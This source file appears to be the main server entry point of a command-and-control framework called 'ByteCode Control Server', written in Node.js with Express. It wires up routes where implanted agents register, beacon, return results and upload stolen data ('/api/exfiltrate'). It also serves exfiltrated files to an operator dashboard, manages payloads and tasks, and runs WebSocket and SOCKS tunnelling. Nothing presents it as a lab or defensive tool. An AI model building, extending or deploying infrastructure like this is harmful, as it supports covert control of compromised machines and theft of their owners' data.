const path = require('path');
const express = require('express');
const cors = require('cors');
const { initializeDatabase } = require('./config/db');
// Initialize database
initializeDatabase();

const app = express();
const PORT = process.env.PORT || 47101;

// ── Middleware ──────────────────────────────────────────
app.use(cors());
app.use(express.json({ limit: '10mb' }));

// Request logger
app.use((req, res, next) => {
  const timestamp = new Date().toISOString();
  const method = req.method;
  const url = req.originalUrl;
  console.log(`[${timestamp}] ${method} ${url}`);
  next();
});

// ── Routes ─────────────────────────────────────────────

// Agent routes (no JWT, uses API key)
const { handleEncryptedTraffic } = require('./middleware/crypto');

app.use('/api/register', handleEncryptedTraffic, require('./routes/register'));
app.use('/api/beacon', handleEncryptedTraffic, require('./routes/beacon'));
app.use('/api/result', handleEncryptedTraffic, require('./routes/results'));
app.use('/api/exfiltrate', handleEncryptedTraffic, require('./routes/exfiltrate'));

// Dashboard routes (JWT protected)
app.use('/api/auth', require('./routes/auth'));
app.use('/api/agents', require('./routes/agents'));
app.use('/api/tasks', require('./routes/tasks'));
app.use('/api/payloads', require('./routes/payloads'));
app.use('/api/tools', require('./routes/tools'));

// Health check
app.get('/api/health', (req, res) => {
  res.json({
    status: 'operational',
    server: 'ByteCode Control Server',
    version: '1.0.0',
    uptime: process.uptime(),
    timestamp: new Date().toISOString()
  });
});

// ── Static Dashboard Files ─────────────────────────────
// Locate dashboard/dist relative to this file
const distPath = path.join(__dirname, '../../dashboard/dist');
app.use(express.static(distPath));
const { getExfilDir } = require('./config/paths');
app.use('/exfiltrated', require('./middleware/auth').verifyToken, (req, res, next) => {
  console.log(`[DOWNLOAD] Request for exfiltrated file: ${req.url}`);
  next();
}, express.static(getExfilDir()));

// Catch-all for SPA routing (must be after /api routes)
app.get('*', (req, res, next) => {
  if (req.url.startsWith('/api')) return next();
  res.sendFile(path.join(distPath, 'index.html'));
});

// 404 handler for API
app.use('/api', (req, res) => {
  res.status(404).json({ error: 'API Endpoint not found' });
});

// Error handler
app.use((err, req, res, next) => {
  console.error('[ERROR]', err.stack);
  res.status(500).json({ error: 'Internal server error' });
});

const http = require('http');
const wsManager = require('./utils/wsManager');
const socksManager = require('./utils/socksManager');

// ── Start ──────────────────────────────────────────────
const server = http.createServer(app);

wsManager.initialize(server);
socksManager.initialize(wsManager);

server.listen(PORT, () => {
  console.log('\x1b[36m');
  console.log('  ██████╗ ██╗   ██╗████████╗███████╗ ██████╗  ██████╗ ██████╗ ███████╗');
  console.log('  ██╔══██╗╚██╗ ██╔╝╚══██╔══╝██╔════╝██╔════╝ ██╔═══██╗██╔══██╗██╔════╝');
  console.log('  ██████╔╝ ╚████╔╝    ██║   █████╗  ██║      ██║   ██║██║  ██║█████╗  ');
  console.log('  ██╔══██╗  ╚██╔╝     ██║   ██╔══╝  ██║      ██║   ██║██║  ██║██╔══╝  ');
  console.log('  ██████╔╝   ██║      ██║   ███████╗╚██████╗ ╚██████╔╝██████╔╝███████╗');
  console.log('  ╚═════╝    ╚═╝      ╚═╝   ╚══════╝ ╚═════╝  ╚═════╝ ╚═════╝ ╚══════╝');
  console.log('\x1b[0m');
  console.log('  \x1b[1m\x1b[34m[SYSTEM CONFIGURATION]\x1b[0m');
  console.log('  \x1b[1m\x1b[32m[+]\x1b[0m Orchestration Hub:  ONLINE on port ' + PORT);
  console.log('  \x1b[1m\x1b[32m[+]\x1b[0m Management Console: http://localhost:' + PORT);
  console.log(`  \x1b[32m[+]\x1b[0m API Endpoint:  \x1b[4mhttp://localhost:${PORT}/api\x1b[0m`);
  console.log(`  \x1b[32m[+]\x1b[0m Real-time Hub: \x1b[1mWS ENABLED\x1b[0m`);
  console.log('');
});
